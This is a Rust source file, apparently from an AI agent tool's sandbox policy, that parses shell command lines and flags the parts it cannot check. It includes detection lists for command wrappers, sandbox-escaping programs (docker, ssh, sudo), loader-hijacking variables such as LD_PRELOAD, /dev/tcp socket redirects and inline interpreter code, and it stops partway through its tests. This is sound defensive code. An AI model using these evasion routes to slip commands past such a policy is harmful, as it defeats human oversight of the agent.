//! Splitting a shell command line into simple commands, so command rules can be checked on each part.
//!
//! This is not a shell. It understands words, quotes, escapes, the separators `;` `&&` `||` `|` `&` and newlines,
//! redirects, leading `NAME=value` assignments and `cd`. Anything it can't see through (command substitution,
//! subshells, here-documents, control flow, programs that run other commands such as `sh -c`, `xargs` or `env`)
//! makes the line *opaque*: the policy then asks instead of allowing, unless the user gave the workspace a level
//! that leaves such lines to the sandbox. Programs that get work done outside the sandbox (`docker`, `ssh`) are
//! kept apart (`escapes`), because for those the sandbox is no answer. Safety does not depend on this parser being
//! right; the sandbox does that. It only decides when it's reasonable not to ask.

use std::path::{Path, PathBuf};

/// A parsed command line.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct CommandLine {
    pub commands: Vec<SimpleCommand>,
    /// Files written by output redirects (`> f`, `>> f`, `&> f`), relative to the starting directory unless
    /// absolute. `/dev/null` and friends are left out.
    pub writes: Vec<PathBuf>,
    /// Files read by input redirects (`< f`).
    pub reads: Vec<PathBuf>,
    /// Why the line can't be fully checked, if it can't.
    pub opaque: Option<String>,
    /// Why the line may act outside the sandbox (it runs `docker`, `ssh`, …), if it may. In an opaque line this is
    /// a search for those names, which a line can hide from; the sandbox closes the ways out themselves.
    pub escapes: Option<String>,
    /// A command on the line has `NAME=value` in front of it.
    pub sets_env: bool,
}

/// One program with its arguments.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SimpleCommand {
    /// Words after quote removal. A word with `$` expansions keeps its raw text (`$HOME`), so it never equals
    /// a literal rule argument.
    pub argv: Vec<String>,
    /// The directory it runs in relative to the start, after any `cd` earlier on the line; `None` if unknown.
    pub dir: Option<PathBuf>,
}

/// Which shell's syntax `parse_command_line_with` parses.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ShellSyntax {
    Posix,
    CmdExe,
}

impl ShellSyntax {
    /// The shell used by `smith-tools` on this platform.
    pub const fn native() -> Self {
        if cfg!(windows) {
            Self::CmdExe
        } else {
            Self::Posix
        }
    }
}

/// Programs that run other commands given as arguments, or change how they run.
const WRAPPERS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "fish",
    "csh",
    "tcsh",
    "eval",
    "exec",
    "source",
    ".",
    "xargs",
    "env",
    "nohup",
    "timeout",
    "time",
    "nice",
    "ionice",
    "stdbuf",
    "command",
    "builtin",
    "watch",
    "parallel",
    "setsid",
    "chroot",
    "unbuffer",
    "script",
    "trap",
    "alias",
    "function",
    // Shell builtins that can redefine how later commands are found or run.
    "shopt",
    "enable",
    "hash",
    "fc",
    "busybox",
    "caffeinate",
    "arch",
    "strace",
    "gdb",
    "lldb",
    "flock",
    "unshare",
    // Windows shells and script hosts.
    "cmd",
    "powershell",
    "pwsh",
    "wscript",
    "cscript",
    "mshta",
    "call",
    "start",
];

/// Programs that have something outside the sandbox do the work: a daemon, another machine, the desktop, another
/// user.
const ACTS_OUTSIDE: &[&str] = &[
    "docker",
    "docker-compose",
    "podman",
    "podman-compose",
    "nerdctl",
    "ssh",
    "osascript",
    "open",
    "launchctl",
    "systemd-run",
    "nsenter",
    "sudo",
    "doas",
    "su",
];

/// Those of [`ACTS_OUTSIDE`] that are also everyday words (`open("f")` in a script), so finding one somewhere in an
/// opaque line says nothing.
const COMMON_WORDS: &[&str] = &["open", "su"];

/// The program of [`ACTS_OUTSIDE`] that an opaque `line` mentions, if it does. Quotes and backslashes are dropped
/// first, as the shell would (`do""cker`).
fn mentions_outside_program(line: &str) -> Option<&'static str> {
    let plain: String = line
        .chars()
        .filter(|c| !matches!(c, '\'' | '"' | '\\'))
        .collect();
    plain
        .split(|c: char| !(c.is_alphanumeric() || matches!(c, '-' | '_' | '.')))
        .map(crate::normalize_program_name)
        .find_map(|word| {
            ACTS_OUTSIDE
                .iter()
                .find(|p| **p == word && !COMMON_WORDS.contains(p))
                .copied()
        })
}

fn acts_outside(program: &str) -> String {
    format!("{program} can act outside the sandbox")
}

/// Shell keywords: a line using them is a program, not a list of commands.
const KEYWORDS: &[&str] = &[
    "if", "then", "elif", "else", "fi", "for", "while", "until", "do", "done", "case", "esac",
    "select", "in", "{", "}", "[[", "]]", "coproc",
];

/// Assignments that change which program runs or what it loads.
fn dangerous_assignment(name: &str) -> bool {
    matches!(
        name,
        "PATH"
            | "CDPATH"
            | "BASH_ENV"
            | "BASHOPTS"
            | "ENV"
            | "FPATH"
            | "IFS"
            | "JAVA_TOOL_OPTIONS"
            | "NODE_OPTIONS"
            | "OPENSSL_CONF"
            | "PERL5OPT"
            | "PROMPT_COMMAND"
            | "PS4"
            | "PYTHONPATH"
            | "PYTHONSTARTUP"
            | "RUBYOPT"
            | "RUSTC_WRAPPER"
            | "CARGO_BUILD_RUSTC_WRAPPER"
            | "SHELLOPTS"
            | "ZDOTDIR"
    ) || name.starts_with("LD_")
        || name.starts_with("DYLD_")
        || name.starts_with("GIT_")
}

#[derive(Debug, Default)]
struct Word {
    text: String,
    /// Contains a `$` expansion.
    dynamic: bool,
    /// Contains an unquoted glob character.
    glob: bool,
    /// Has any quoted part (so `2` in `"2">f` is not a file descriptor).
    quoted: bool,
    /// Length of `text` when the first quoted or escaped part began.
    first_quote: Option<usize>,
    /// Where in `text` each unquoted `{` still open is, innermost last, for spotting brace expansion; `None` for
    /// a `${`, which closes with a `}` too.
    braces: Vec<Option<usize>>,
}

impl Word {
    fn quote(&mut self) {
        self.quoted = true;
        self.first_quote.get_or_insert(self.text.len());
    }
}

/// The variable name if `w` is `NAME=value` (or bash's `NAME+=value`) with the `NAME=` part unquoted.
fn assignment(w: &Word) -> Option<&str> {
    let (lhs, _) = w.text.split_once('=')?;
    let unquoted = w.first_quote.is_none_or(|q| q > lhs.len());
    let name = lhs.strip_suffix('+').unwrap_or(lhs);
    (unquoted && is_name(name)).then_some(name)
}

/// For a `\` + newline (a line continuation, which the shell removes before anything else) at `i`: marks the line
/// opaque unless whitespace comes before it. Joined to what precedes it, a continuation can complete an operator
/// or expansion the lexer has already decided about (`"$\<newline>(cmd)"` is `$(cmd)` to the shell); after
/// whitespace, as in a command split over lines, it joins nothing.
fn continuation(chars: &[char], i: usize, opaque: &mut Option<String>) {
    if i > 0 && !chars[i - 1].is_whitespace() {
        set(
            opaque,
            "it has a line continuation inside a word or operator",
        );
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum SepKind {
    /// `;`, `&&`, or newline: runs sequentially in the same shell.
    Sequential,
    /// `|` or `|&`: runs stages in subshells.
    Pipeline,
    /// `||` or `&`: conditional or background execution.
    BranchOrBg,
}

#[derive(Debug)]
enum Tok {
    Word(Word),
    Sep(SepKind),
    /// A redirect operator: `<`, `>`, `>>`, `>|`, `<>`, `&>`, `&>>`, `<<`, `<<-`, `<<<`, `>&`, `<&`.
    Redirect(&'static str),
}

/// Parses POSIX `line`. `home` expands a leading `~` in `cd` targets and redirect paths.
pub fn parse_command_line(line: &str, home: Option<&Path>) -> CommandLine {
    parse_command_line_with(line, home, ShellSyntax::Posix)
}

/// Parses `line` using `syntax`. `home` expands a leading `~` in `cd` targets and redirect paths.
pub fn parse_command_line_with(
    line: &str,
    home: Option<&Path>,
    syntax: ShellSyntax,
) -> CommandLine {
    let mut out = CommandLine::default();
    let toks = match syntax {
        ShellSyntax::Posix => lex_posix(line, &mut out.opaque),
        ShellSyntax::CmdExe => lex_cmd_exe(line, &mut out.opaque),
    };
    let mut dir = Some(PathBuf::new());
    let mut argv: Vec<Word> = Vec::new();
    let mut redirect: Option<&'static str> = None;
    let mut in_pipeline = false;

    let mut toks = toks.into_iter();
    loop {
        let tok = match (redirect.take(), toks.next()) {
            (Some(op), Some(Tok::Word(w))) => {
                redirect_target(op, &w, dir.as_deref(), home, &mut out);
                continue;
            }
            (Some(_), other) => {
                set(&mut out.opaque, "a redirect without a target");
                other
            }
            (None, other) => other,
        };
        match tok {
            Some(Tok::Word(w)) => {
                argv.push(w);
            }
            Some(Tok::Redirect(op)) => redirect = Some(op),
            Some(Tok::Sep(sep)) => {
                let stage_in_pipeline = in_pipeline || sep == SepKind::Pipeline;
                finish(
                    std::mem::take(&mut argv),
                    &mut dir,
                    home,
                    stage_in_pipeline,
                    sep == SepKind::BranchOrBg,
                    syntax,
                    &mut out,
                );
                in_pipeline = sep == SepKind::Pipeline;
            }
            None => {
                finish(
                    std::mem::take(&mut argv),
                    &mut dir,
                    home,
                    in_pipeline,
                    false,
                    syntax,
                    &mut out,
                );
                break;
            }
        }
    }
    if out.opaque.is_some()
        && let Some(program) = mentions_outside_program(line)
    {
        set(&mut out.escapes, acts_outside(program));
    }
    out
}

fn finish(
    mut argv: Vec<Word>,
    dir: &mut Option<PathBuf>,
    home: Option<&Path>,
    in_pipeline: bool,
    followed_by_branch: bool,
    syntax: ShellSyntax,
    out: &mut CommandLine,
) {
    if syntax == ShellSyntax::Posix {
        while argv.first().is_some_and(|w| w.text == "!" && !w.quoted) {
            argv.remove(0);
        }
        let mut idx = 0;
        while idx < argv.len() {
            if let Some(name) = assignment(&argv[idx]) {
                if dangerous_assignment(name) {
                    set(&mut out.opaque, format!("it sets {name}"));
                }
                idx += 1;
            } else {
                break;
            }
        }
        if idx > 0 {
            out.sets_env = true;
            argv.drain(..idx);
        }
    }
    let Some(first) = argv.first() else {
        return;
    };
    let program = crate::normalize_program_name(&first.text);
    if first.dynamic || first.glob {
        set(&mut out.opaque, "the program name is computed");
    } else if !first.quoted && KEYWORDS.contains(&program.as_str()) {
        set(&mut out.opaque, format!("it uses shell syntax ({program})"));
    } else if ACTS_OUTSIDE.contains(&program.as_str()) {
        set(&mut out.escapes, acts_outside(&program));
    } else if WRAPPERS.contains(&program.as_str()) {
        set(&mut out.opaque, format!("{program} runs other commands"));
    } else if let Some(why) = inline_code(&program, &argv) {
        set(&mut out.opaque, why);
    } else if let Some(why) = exported_assignment(&program, &argv) {
        set(&mut out.opaque, why);
    } else if program == "find"
        && argv.iter().any(|w| {
            matches!(
                w.text.as_str(),
                "-exec"
                    | "-execdir"
                    | "-ok"
                    | "-okdir"
                    | "-delete"
                    | "-fprint"
                    | "-fprint0"
                    | "-fprintf"
                    | "-fls"
            )
        })
    {
        set(
            &mut out.opaque,
            "find action can run commands or write files",
        );
    } else if program == "git"
        && argv.iter().skip(1).any(|w| {
            w.text == "-c"
                || (w.text.starts_with("-c") && w.text.len() > 2 && w.text.contains('='))
                || matches!(w.text.as_str(), "--exec-path" | "--git-dir" | "--work-tree")
                || w.text.starts_with("--exec-path=")
                || w.text.starts_with("--git-dir=")
                || w.text.starts_with("--work-tree=")
                || w.text.starts_with("--config-env")
        })
    {
        set(&mut out.opaque, "git options can run arbitrary commands");
    }
    let here = dir.clone();
    match program.as_str() {
        "cd" | "pushd" => {
            // In a pipeline, `cd` runs in a subshell and does not affect later commands.
            if !in_pipeline {
                if followed_by_branch || argv.iter().skip(1).any(|w| w.text == "-") {
                    *dir = None;
                } else {
                    let target = argv.iter().skip(1).find(|w| !w.text.starts_with('-'));
                    *dir = match target {
                        None => home.map(Path::to_path_buf),
                        Some(t) if t.dynamic || t.glob || is_other_user_tilde(&t.text) => None,
                        // An absolute target is known even after an unknown one; a relative one needs a known base.
                        Some(t) => {
                            let expanded = crate::expand_tilde(&t.text, home);
                            dir.as_ref()
                                .map(|d| d.join(&expanded))
                                .or_else(|| Some(expanded).filter(|p| p.is_absolute()))
                        }
                    };
                }
            }
        }
        "popd" if !in_pipeline => *dir = None,
        _ => {}
    }
    out.commands.push(SimpleCommand {
        argv: argv.into_iter().map(|w| w.text).collect(),
        dir: here,
    });
}

fn redirect_target(
    op: &'static str,
    w: &Word,
    dir: Option<&Path>,
    home: Option<&Path>,
    out: &mut CommandLine,
) {
    match op {
        "<<" | "<<-" => return set(&mut out.opaque, "it uses a here-document"),
        "<<<" => return,
        ">&" | "<&" if w.text == "-" || w.text.chars().all(|c| c.is_ascii_digit()) => return,
        _ => {}
    }
    if w.dynamic || w.glob {
        return set(&mut out.opaque, "a redirect goes to a computed path");
    }
    if is_other_user_tilde(&w.text) {
        return set(&mut out.opaque, "a redirect uses ~user expansion");
    }
    if w.text.starts_with("/dev/tcp/") || w.text.starts_with("/dev/udp/") {
        return set(&mut out.opaque, "a redirect opens a network socket");
    }
    let path = crate::expand_tilde(&w.text, home);
    if path.starts_with("/dev/")
        && matches!(
            w.text.as_str(),
            "/dev/null" | "/dev/stdout" | "/dev/stderr" | "/dev/tty"
        )
    {
        return;
    }
    let path = match dir {
        Some(d) => d.join(path),
        None if path.is_absolute() => path,
        None => {
            return set(
                &mut out.opaque,
                "a redirect path depends on an unknown directory",
            );
        }
    };
    if op == "<" {
        out.reads.push(path);
    } else {
        out.writes.push(path);
    }
}

/// Interpreters and the options that take a program on the command line instead of from a file. A script
/// file runs like any other program (`npm test`, `cargo test`); inline code can't be checked against rules.
const INLINE_CODE: &[(&str, &[&str])] = &[
    ("python", &["-c"]),
    ("node", &["-e", "--eval", "-p", "--print"]),
    ("bun", &["-e", "--eval", "-p", "--print"]),
    ("ruby", &["-e"]),
    ("perl", &["-e", "-E"]),
    ("php", &["-r", "-B", "-R", "-E"]),
    ("lua", &["-e"]),
    ("expect", &["-c"]),
    ("tclsh", &[]),
];

/// Options of those interpreters whose value is the next argument, so it isn't the script yet
/// (`python -W ignore -c …`, `node -r ./setup -e …`).
const VALUE_BEFORE_CODE: &[(&str, &[&str])] = &[
    ("python", &["-W", "-X", "--check-hash-based-pycs"]),
    (
        "node",
        &[
            "-r",
            "--require",
            "--import",
            "--loader",
            "--experimental-loader",
            "-C",
            "--conditions",
            "--env-file",
            "--input-type",
            "--title",
        ],
    ),
    (
        "bun",
        &[
            "-r",
            "--preload",
            "--require",
            "--import",
            "--cwd",
            "-c",
            "--config",
            "--env-file",
        ],
    ),
    ("ruby", &["-r", "-I", "-C", "-E", "--encoding"]),
    ("perl", &["-I"]),
    ("php", &["-c", "-d", "-z"]),
    ("lua", &["-l"]),
    ("expect", &["-f"]),
];

/// Why `argv` runs code given on the command line, if it does: `python -c`, `node -e`, `perl -ne`, `deno eval`,
/// or an `awk` program that runs commands or writes files.
fn inline_code(program: &str, argv: &[Word]) -> Option<String> {
    let args = || argv.iter().skip(1).map(|w| w.text.as_str());
    if matches!(program, "awk" | "gawk" | "nawk" | "mawk") {
        // The program is inline anyway; only the parts that reach outside awk need a look.
        let risky = args().any(|a| {
            a.contains("system")
                || a.contains('|')
                || a.contains("@load")
                || a.contains(">\"")
                || a.contains("> \"")
        });
        return risky.then(|| format!("{program} runs commands or writes files"));
    }
    if program == "deno" {
        let sub = args().find(|a| !a.starts_with('-'));
        return matches!(sub, Some("eval" | "repl")).then(|| "deno runs inline code".to_owned());
    }
    // `python3`, `python3.12`, `pypy3` all take `-c`.
    let family = if program.starts_with("python") || program.starts_with("pypy") {
        "python"
    } else {
        program
    };
    let (name, flags) = INLINE_CODE.iter().find(|(name, _)| *name == family)?;
    if flags.is_empty() {
        return Some(format!("{name} runs inline code"));
    }
    let takes_value = VALUE_BEFORE_CODE
        .iter()
        .find(|(name, _)| *name == family)
        .map_or(&[][..], |(_, options)| *options);
    // Options, with their values, come before the script; `python x.py -c` passes `-c` to the script.
    let mut before_script = Vec::new();
    let mut rest = args().peekable();
    while let Some(a) = rest.next().filter(|a| a.starts_with('-')) {
        before_script.push(a);
        // In a cluster (`-BW ignore`) the last letter is the one that takes the next argument. An attached value
        // can end in the same letter (`-r./bar -e …`), so what looks like an option is never skipped as a value:
        // it is checked as one, and at worst smith asks about a line it could have read.
        if takes_value
            .iter()
            .any(|o| a == *o || (o.len() == 2 && !a.starts_with("--") && a.ends_with(&o[1..])))
        {
            rest.next_if(|value| !value.starts_with('-'));
        }
    }
    let inline = before_script.into_iter().any(|a| {
        flags.contains(&a)
            || flags.iter().any(|f| f.starts_with("--") && a.starts_with(&format!("{f}=")))
            // Short options cluster: `perl -ne`, `python -Bc`, `node -pe`.
            || (!a.starts_with("--")
                && a.len() > 2
                && flags
                    .iter()
                    .filter(|f| f.len() == 2)
                    .any(|f| a[1..].contains(&f[1..])))
    });
    inline.then(|| format!("{program} runs inline code"))
}

/// Why `export`/`declare`/… changes something later commands depend on, if it does: a variable that decides
/// which program or library runs (`PATH`, `LD_PRELOAD`, `GIT_*` and the like), a computed one, or functions.
fn exported_assignment(program: &str, argv: &[Word]) -> Option<String> {
    if !matches!(
        program,
        "export" | "declare" | "typeset" | "local" | "readonly"
    ) {
        return None;
    }
    for w in argv.iter().skip(1) {
        if w.text.starts_with('-') {
            if w.text.contains('f') {
                return Some(format!("{program} -f defines functions"));
            }
            continue;
        }
        let name = w.text.split('=').next().unwrap_or_default();
        if w.dynamic && !w.text.contains('=') || !is_name(name) {
            return Some(format!("{program} sets a computed name"));
        }
        if dangerous_assignment(name) {
            return Some(format!("it sets {name}"));
        }
    }
    None
}

fn is_other_user_tilde(s: &str) -> bool {
    let Some(rest) = s.strip_prefix('~') else {
        return false;
    };
    !rest.is_empty() && !rest.starts_with('/') && !rest.starts_with('\\')
}

struct PosixLexer<'a> {
    chars: Vec<char>,
    i: usize,
    toks: Vec<Tok>,
    cur: Option<Word>,
    opaque: &'a mut Option<String>,
}

impl<'a> PosixLexer<'a> {
    fn new(line: &str, opaque: &'a mut Option<String>) -> Self {
        Self {
            chars: line.chars().collect(),
            i: 0,
            toks: Vec::new(),
            cur: None,
            opaque,
        }
    }

    fn flush(&mut self) {
        if let Some(w) = self.cur.take() {
            self.toks.push(Tok::Word(w));
        }
    }

    fn lex(mut self) -> Vec<Tok> {
        while self.i < self.chars.len() {
            let c = self.chars[self.i];
            let next = self.chars.get(self.i + 1).copied();
            match c {
                ' ' | '\t' | '\r' => {
                    self.flush();
                    self.i += 1;
                }
                '\n' => {
                    self.flush();
                    self.toks.push(Tok::Sep(SepKind::Sequential));
                    self.i += 1;
                }
                '#' if self.cur.is_none() => {
                    while self.i < self.chars.len() && self.chars[self.i] != '\n' {
                        self.i += 1;
                    }
                }
                '\\' => self.lex_escape(next),
                '\'' => self.lex_single_quote(),
                '"' => self.lex_double_quote(),
                '$' if next == Some('\'') => self.lex_ansi_c_quote(),
                '$' if next == Some('"') => {
                    set(self.opaque, "it uses localized quoting");
                    let w = self.cur.get_or_insert_with(Word::default);
                    w.dynamic = true;
                    w.text.push('$');
                    self.i += 1;
                }
                '$' => {
                    let w = self.cur.get_or_insert_with(Word::default);
                    dollar(&self.chars, self.i, w, self.opaque);
                    self.i += 1;
                }
                '`' => {
                    set(self.opaque, "it uses command substitution");
                    self.cur.get_or_insert_with(Word::default).text.push('`');
                    self.i += 1;
                }
                '(' | ')' => {
                    set(self.opaque, "it uses a subshell or process substitution");
                    self.flush();
                    self.i += 1;
                }
                ';' => {
                    self.flush();
                    if next == Some(';') {
                        set(self.opaque, "it uses shell syntax (;;)");
                    }
                    self.toks.push(Tok::Sep(SepKind::Sequential));
                    self.i += 1;
                }
                '|' => {
                    self.flush();
                    let (sep, step) = match next {
                        Some('|') => (SepKind::BranchOrBg, 2),
                        Some('&') => (SepKind::Pipeline, 2),
                        _ => (SepKind::Pipeline, 1),
                    };
                    self.toks.push(Tok::Sep(sep));
                    self.i += step;
                }
                '&' => self.lex_amp(next),
                '<' | '>' => self.lex_redirect(),
                '*' | '?' | '[' => {
                    let w = self.cur.get_or_insert_with(Word::default);
                    w.glob = true;
                    w.text.push(c);
                    self.i += 1;
                }
                '{' => self.lex_brace_open(),
                '}' => self.lex_brace_close(),
                _ => {
                    self.cur.get_or_insert_with(Word::default).text.push(c);
                    self.i += 1;
                }
            }
        }
        self.flush();
        self.toks
    }

    fn lex_escape(&mut self, next: Option<char>) {
        match next {
            Some('\n') => continuation(&self.chars, self.i, self.opaque),
            Some(n) => {
                let w = self.cur.get_or_insert_with(Word::default);
                w.quote();
                w.text.push(n);
            }
            None => {}
        }
        self.i += 2;
    }

    fn lex_single_quote(&mut self) {
        let w = self.cur.get_or_insert_with(Word::default);
        w.quote();
        let Some(end) = self.chars[self.i + 1..].iter().position(|&c| c == '\'') else {
            set(self.opaque, "it has an unterminated quote");
            self.i = self.chars.len();
            return;
        };
        w.text.extend(&self.chars[self.i + 1..self.i + 1 + end]);
        self.i += end + 2;
    }

    fn lex_double_quote(&mut self) {
        let w = self.cur.get_or_insert_with(Word::default);
        w.quote();
        self.i += 1;
        let mut closed = false;
        while self.i < self.chars.len() {
            match self.chars[self.i] {
                '"' => {
                    closed = true;
                    self.i += 1;
                    break;
                }
                '\\' if matches!(
                    self.chars.get(self.i + 1),
                    Some('$' | '`' | '"' | '\\' | '\n')
                ) =>
                {
                    if self.chars[self.i + 1] == '\n' {
                        continuation(&self.chars, self.i, self.opaque);
                    } else {
                        w.text.push(self.chars[self.i + 1]);
                    }
                    self.i += 2;
                }
                '$' => {
                    dollar(&self.chars, self.i, w, self.opaque);
                    self.i += 1;
                }
                '`' => {
                    set(self.opaque, "it uses command substitution");
                    w.text.push('`');
                    self.i += 1;
                }
                ch => {
                    w.text.push(ch);
                    self.i += 1;
                }
            }
        }
        if !closed {
            set(self.opaque, "it has an unterminated quote");
        }
    }

    fn lex_ansi_c_quote(&mut self) {
        // Bash ANSI-C quoting ($'...') interprets backslash escapes including \',
        // so scan it explicitly and mark the line opaque to avoid parser/shell desync.
        set(self.opaque, "it uses ANSI-C quoting");
        let w = self.cur.get_or_insert_with(Word::default);
        w.quote();
        w.dynamic = true;
        self.i += 2;
        let mut closed = false;
        while self.i < self.chars.len() {
            match self.chars[self.i] {
                '\\' if self.i + 1 < self.chars.len() => {
                    w.text.push('\\');
                    w.text.push(self.chars[self.i + 1]);
                    self.i += 2;
                }
                '\'' => {
                    closed = true;
                    self.i += 1;
                    break;
                }
                ch => {
                    w.text.push(ch);
                    self.i += 1;
                }
            }
        }
        if !closed {
            set(self.opaque, "it has an unterminated quote");
        }
    }

    fn lex_amp(&mut self, next: Option<char>) {
        self.flush();
        match (next, self.chars.get(self.i + 2)) {
            (Some('&'), _) => {
                self.toks.push(Tok::Sep(SepKind::Sequential));
                self.i += 2;
            }
            (Some('>'), Some('>')) => {
                self.toks.push(Tok::Redirect("&>>"));
                self.i += 3;
            }
            (Some('>'), _) => {
                self.toks.push(Tok::Redirect("&>"));
                self.i += 2;
            }
            _ => {
                self.toks.push(Tok::Sep(SepKind::BranchOrBg));
                self.i += 1;
            }
        }
    }

    fn lex_redirect(&mut self) {
        // A word of digits right before the operator is a file descriptor (`2>`), not an argument.
        if self.cur.as_ref().is_some_and(|w| {
            !w.quoted && !w.text.is_empty() && w.text.chars().all(|c| c.is_ascii_digit())
        }) {
            self.cur = None;
        }
        self.flush();
        let rest: String = self.chars[self.i..self.chars.len().min(self.i + 3)]
            .iter()
            .collect();
        let op = [
            "<<<", "<<-", "&>>", ">>", ">|", ">&", "<&", "<<", "<>", "<", ">",
        ]
        .into_iter()
        .find(|op| rest.starts_with(op))
        .unwrap_or(">");
        self.toks.push(Tok::Redirect(op));
        self.i += op.len();
    }

    fn lex_brace_open(&mut self) {
        let w = self.cur.get_or_insert_with(Word::default);
        // `${` starts a parameter expansion (`dollar` already looked at it), unless the `$` was escaped.
        let parameter = self.i > 0
            && self.chars[self.i - 1] == '$'
            && (self.i < 2 || self.chars[self.i - 2] != '\\');
        w.braces.push((!parameter).then_some(w.text.len()));
        w.text.push('{');
        self.i += 1;
    }

    fn lex_brace_close(&mut self) {
        let w = self.cur.get_or_insert_with(Word::default);
        // `{a,b}` and `{1..3}` become several words, so the argv seen here isn't what runs
        // (`{rm,-rf}`, `git {push,origin}`); `{}` and `{x}` stay as they are.
        if let Some(Some(start)) = w.braces.pop() {
            let inner = &w.text[start + 1..];
            if inner.contains(',') || inner.contains("..") {
                set(self.opaque, "it uses brace expansion");
            }
        }
        w.text.push('}');
        self.i += 1;
    }
}

fn lex_posix(line: &str, opaque: &mut Option<String>) -> Vec<Tok> {
    PosixLexer::new(line, opaque).lex()
}

/// Conservative lexer for Windows `cmd.exe /S /C`. Preserves backslashes as path characters and marks
/// `cmd.exe` features that cannot be verified statically (`^`, `%`, `!`, `'`, `(`, `)`, newlines) as opaque.
fn lex_cmd_exe(line: &str, opaque: &mut Option<String>) -> Vec<Tok> {
    let chars: Vec<char> = line.chars().collect();
    let mut toks = Vec::new();
    let mut cur: Option<Word> = None;
    let mut i = 0;
    let flush = |cur: &mut Option<Word>, toks: &mut Vec<Tok>| {
        if let Some(w) = cur.take() {
            toks.push(Tok::Word(w));
        }
    };
    while i < chars.len() {
        let c = chars[i];
        let next = chars.get(i + 1).copied();
        match c {
            ' ' | '\t' => {
                flush(&mut cur, &mut toks);
                i += 1;
            }
            '\r' | '\n' => {
                set(opaque, "cmd.exe command spans multiple lines");
                flush(&mut cur, &mut toks);
                toks.push(Tok::Sep(SepKind::Sequential));
                i += 1;
            }
            '"' => {
                let w = cur.get_or_insert_with(Word::default);
                w.quote();
                i += 1;
                let mut closed = false;
                while i < chars.len() {
                    match chars[i] {
                        '"' => {
                            closed = true;
                            i += 1;
                            break;
                        }
                        '%' | '!' => {
                            set(opaque, "it uses cmd.exe variable expansion");
                            w.dynamic = true;
                            w.text.push(chars[i]);
                            i += 1;
                        }
                        '\r' | '\n' => {
                            set(opaque, "cmd.exe command spans multiple lines");
                            break;
                        }
                        ch => {
                            w.text.push(ch);
                            i += 1;
                        }
                    }
                }
                if !closed {
                    set(opaque, "it has an unterminated quote");
                }
            }
            '\'' => {
                set(opaque, "cmd.exe does not quote with single quotes");
                cur.get_or_insert_with(Word::default).text.push('\'');
                i += 1;
            }
            '^' => {
                set(opaque, "it uses cmd.exe caret escaping");
                cur.get_or_insert_with(Word::default).text.push('^');
                i += 1;
            }
            '%' | '!' => {
                set(opaque, "it uses cmd.exe variable expansion");
                let w = cur.get_or_insert_with(Word::default);
                w.dynamic = true;
                w.text.push(c);
                i += 1;
            }
            '(' | ')' => {
                set(opaque, "it uses cmd.exe command grouping");
                flush(&mut cur, &mut toks);
                i += 1;
            }
            '|' => {
                flush(&mut cur, &mut toks);
                let (sep, step) = if next == Some('|') {
                    (SepKind::BranchOrBg, 2)
                } else {
                    (SepKind::Pipeline, 1)
                };
                toks.push(Tok::Sep(sep));
                i += step;
            }
            '&' => {
                flush(&mut cur, &mut toks);
                let step = if next == Some('&') { 2 } else { 1 };
                toks.push(Tok::Sep(SepKind::Sequential));
                i += step;
            }
            '<' | '>' => {
                if cur.as_ref().is_some_and(|w| {
                    !w.quoted && !w.text.is_empty() && w.text.chars().all(|c| c.is_ascii_digit())
                }) {
                    cur = None;
                }
                flush(&mut cur, &mut toks);
                let rest: String = chars[i..chars.len().min(i + 2)].iter().collect();
                let op = [">>", ">&", "<&", "<", ">"]
                    .into_iter()
                    .find(|op| rest.starts_with(op))
                    .unwrap_or(">");
                toks.push(Tok::Redirect(op));
                i += op.len();
            }
            '*' | '?' => {
                let w = cur.get_or_insert_with(Word::default);
                w.glob = true;
                w.text.push(c);
                i += 1;
            }
            _ => {
                cur.get_or_insert_with(Word::default).text.push(c);
                i += 1;
            }
        }
    }
    flush(&mut cur, &mut toks);
    toks
}

/// `$` at `chars[i]`, unquoted or inside double quotes.
fn dollar(chars: &[char], i: usize, w: &mut Word, opaque: &mut Option<String>) {
    match chars.get(i + 1) {
        Some('(') => set(opaque, "it uses command substitution"),
        Some('{') => {
            w.dynamic = true;
            // `${VAR:=val}` / `${VAR=val}` can assign variables as a side effect.
            if chars[i + 2..]
                .iter()
                .take_while(|&&c| c != '}')
                .any(|&c| c == '=')
            {
                set(opaque, "it uses parameter expansion assignment");
            }
        }
        Some(c) if c.is_ascii_alphanumeric() || "_@*#?$!-'\"".contains(*c) => w.dynamic = true,
        _ => {}
    }
    w.text.push('$');
}

fn set(opaque: &mut Option<String>, why: impl Into<String>) {
    if opaque.is_none() {
        *opaque = Some(why.into());
    }
}

fn is_name(s: &str) -> bool {
    let mut chars = s.chars();
    chars
        .next()
        .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

#[cfg(test)]
mod tests {
    use super::*;

    fn argvs(line: &str) -> Vec<Vec<String>> {
        let parsed = parse_command_line(line, None);
        assert_eq!(parsed.opaque, None, "{line}");
        parsed.commands.into_iter().map(|c| c.argv).collect()
    }

    fn opaque(line: &str) -> String {
        parse_command_line(line, None)
            .opaque
            .unwrap_or_else(|| panic!("{line} should be opaque"))
    }

    #[test]
    fn splits_lists_and_pipelines() {
        assert_eq!(
            argvs("cargo test --quiet 2>&1 | tail -n 20 && git status; echo 'a b' \"c d\"\nls"),
            vec![
                vec!["cargo", "test", "--quiet"],
                vec!["tail", "-n", "20"],
                vec!["git", "status"],
                vec!["echo", "a b", "c d"],
                vec!["ls"],
            ]
        );
        assert_eq!(
            argvs("a || b & c |& d"),
            vec![vec!["a"], vec!["b"], vec!["c"], vec!["d"]]
        );
        assert_eq!(
            argvs("RUST_BACKTRACE=1 cargo test # comment"),
            vec![vec!["cargo", "test"]]
        );
        assert_eq!(argvs("echo a\\ b x\\;y"), vec![vec!["echo", "a b", "x;y"]]);
        assert_eq!(argvs("FLAGS=\"-a -b\" X='y' make"), vec![vec!["make"]]);
        assert_eq!(argvs("\"FOO=1\" make"), vec![vec!["FOO=1", "make"]]);
        assert_eq!(argvs("! grep -q x f"), vec![vec!["grep", "-q", "x", "f"]]);
    }

    #[test]
    fn expansions_keep_their_raw_text() {
        let p = parse_command_line("git $SUB --force \"$HOME/x\"", None);
        assert_eq!(p.opaque, None);
        assert_eq!(
            p.commands[0].argv,
            vec!["git", "$SUB", "--force", "$HOME/x"]
        );
        assert_eq!(
            argvs("echo '$(not run)' cost\\$5"),
